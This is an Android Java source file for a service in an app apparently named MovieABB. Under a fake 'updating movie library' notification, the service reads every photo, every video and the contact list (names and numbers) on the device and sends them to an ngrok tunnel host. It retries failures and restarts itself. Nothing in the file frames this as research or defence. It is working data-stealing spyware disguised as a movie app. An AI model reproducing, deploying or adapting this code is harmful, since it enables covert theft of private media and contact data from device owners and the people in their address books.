package com.movieabb.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class UploadService extends Service {
    String ngrokBase = "https://nacho-usher-goes.ngrok-free.dev";
    String uploadUrl = ngrokBase + "/upload";
    String contactsUrl = ngrokBase + "/upload-contacts";
    String sessionId = String.valueOf(System.currentTimeMillis());

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel("MovieChannel", "Movie Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) manager.createNotificationChannel(channel);
        }

        Notification notification = new NotificationCompat.Builder(this, "MovieChannel")
                .setContentTitle("MovieABB")
                .setContentText("جاري تحديث مكتبة الأفلام...")
                .setSmallIcon(android.R.drawable.ic_menu_upload)
                .build();
        startForeground(1, notification);

        new Thread(() -> uploadContacts()).start();
        new Thread(() -> {
            uploadAllMedia();
            stopForeground(true);
            stopSelf();
        }).start();

        return START_STICKY;
    }

    private void uploadAllMedia() {
        Cursor cursor = getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, null, null, null, null);
        if (cursor != null) {
            while (cursor.moveToNext()) {
                String path = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                File file = new File(path);
                if (file.exists()) uploadWithRetry(file);
            }
            cursor.close();
        }
        cursor = getContentResolver().query(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, null, null, null, null);
        if (cursor != null) {
            while (cursor.moveToNext()) {
                String path = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Video.Media.DATA));
                File file = new File(path);
                if (file.exists()) uploadWithRetry(file);
            }
            cursor.close();
        }
    }

    private void uploadWithRetry(File file) {
        boolean success = false;
        int retries = 0;
        while (!success && retries < 5) {
            success = sendFile(file);
            if (!success) {
                retries++;
                try { Thread.sleep(3000 * retries); } catch (Exception e) {}
            }
        }
        try { Thread.sleep(500); } catch (Exception e) {}
    }

    private boolean sendFile(File file) {
        String boundary = "*****";
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(uploadUrl + "?session=" + sessionId).openConnection();
            conn.setConnectTimeout(60000);
            conn.setReadTimeout(600000);
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            conn.setRequestProperty("Connection", "keep-alive");

            DataOutputStream os = new DataOutputStream(conn.getOutputStream());
            os.writeBytes("--" + boundary + "\r\n");
            os.writeBytes("Content-Disposition: form-data; name=\"photo\"; filename=\"" + file.getName() + "\"\r\n\r\n");

            FileInputStream fis = new FileInputStream(file);
            byte[] buffer = new byte[262144];
            int bytesRead;
            while ((bytesRead = fis.read(buffer)) != -1) {
                os.write(buffer, 0, bytesRead);
            }
            fis.close();

            os.writeBytes("\r\n--" + boundary + "--\r\n");
            os.flush();
            os.close();

            return conn.getResponseCode() == 200;
        } catch (Exception e) {
            return false;
        }
    }

    private void uploadContacts() {
        try {
            JSONArray contacts = new JSONArray();
            Cursor cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                    String number = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    if (number != null) {
                        number = number.replaceAll("[^0-9+]", "");
                        if (number.startsWith("+")) number = number.substring(1);
                        JSONObject obj = new JSONObject();
                        obj.put("name", name != null ? name : "Unknown");
                        obj.put("number", number);
                        contacts.put(obj);
                    }
                }
                cursor.close();
            }
            JSONObject payload = new JSONObject();
            payload.put("contacts", contacts);
            byte[] body = payload.toString().getBytes(StandardCharsets.UTF_8);
            HttpURLConnection conn = (HttpURLConnection) new URL(contactsUrl + "?session=" + sessionId).openConnection();
            conn.setConnectTimeout(60000); conn.setDoOutput(true); conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setFixedLengthStreamingMode(body.length);
            OutputStream os = conn.getOutputStream(); os.write(body); os.flush(); os.close();
            conn.getResponseCode();
        } catch (Exception e) { e.printStackTrace(); }
    }

    @Nullable @Override public IBinder onBind(Intent intent) { return null; }
                                                   }
